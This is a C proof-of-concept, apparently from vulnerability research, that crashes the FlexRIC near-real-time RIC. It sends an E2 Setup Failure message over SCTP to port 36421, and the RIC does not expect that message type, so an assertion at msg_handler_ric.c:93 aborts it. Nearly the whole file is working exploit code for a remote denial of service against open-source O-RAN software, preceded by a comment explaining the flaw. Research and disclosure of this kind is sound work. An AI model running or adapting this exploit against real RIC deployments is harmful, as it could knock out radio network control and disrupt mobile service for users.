/* PB1-SIM-008: Crash at msg_handler_ric.c:93
 * Sends an E2AP PDU with a procedure code / outcome combination that maps to
 * a non-whitelisted e2_msg_type_t. The RIC's check_valid_msg_type() whitelists
 * only 15 of 35 msg_type values; the assert fires for the rest.
 *
 * Target: E2_SETUP_FAILURE (msg_type=13) via ProcedureCode 1 (E2setup) +
 * unsuccessfulOutcome. The RIC never expects to RECEIVE a setup failure (it
 * sends them), so msg_type 13 is not in the whitelist.
 *
 * Uses FlexRIC's e2ap_enc_setup_failure_asn() to produce valid PER, since
 * the target is the msg_type dispatch, not the message content.
 * Compile with --needs-asn.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <stdbool.h>
#include <stdint.h>

/* ---- Inline FlexRIC type definitions ---- */

typedef struct {
  size_t len;
  uint8_t *buf;
} byte_array_t;

typedef enum {
  CAUSE_NOTHING, CAUSE_RICREQUEST, CAUSE_RICSERVICE, CAUSE_E2NODE,
  CAUSE_TRANSPORT, CAUSE_PROTOCOL, CAUSE_MISC
} cause_e;

typedef struct {
  cause_e present;
  union {
    int ricRequest;
    int ricService;
    int e2Node;
    int transport;
    int protocol;
    int misc;
  };
} cause_t;

typedef int e2ap_time_to_wait_e;

typedef struct { int dummy; } criticality_diagnostics_t;
typedef struct { int dummy; } transport_layer_information_t;

typedef struct {
  uint8_t trans_id;
  cause_t cause;
  e2ap_time_to_wait_e* time_to_wait_ms;       /* optional, NULL = absent */
  criticality_diagnostics_t* crit_diag;        /* optional, NULL = absent */
  transport_layer_information_t* tl_info;      /* optional, NULL = absent */
} e2_setup_failure_t;

extern byte_array_t e2ap_enc_setup_failure_asn(const e2_setup_failure_t* sf);

#define E2AP_PPID 18

int main(void) {
    e2_setup_failure_t sf;
    memset(&sf, 0, sizeof(sf));
    sf.trans_id = 1;
    sf.cause.present = CAUSE_PROTOCOL;
    sf.cause.protocol = 0; /* transfer-syntax-error */

    byte_array_t per = e2ap_enc_setup_failure_asn(&sf);
    if (!per.buf || per.len == 0) {
        fprintf(stderr, "Encode setup failure FAILED\n");
        return 1;
    }
    printf("Encoded E2 Setup Failure: %zu bytes\n", per.len);

    /* Hexdump */
    printf("PER hex:");
    for (size_t i = 0; i < per.len && i < 64; i++)
        printf(" %02X", per.buf[i]);
    printf("\n");

    /* Send via SCTP */
    int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); return 1; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(36421);
    inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(fd); return 1;
    }
    printf("Connected to RIC\n");

    int ret = sctp_sendmsg(fd, per.buf, per.len, NULL, 0,
                           htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); }
    else { printf("Sent %d bytes\n", ret); }

    usleep(2000000);
    close(fd);
    free(per.buf);
    return 0;
}
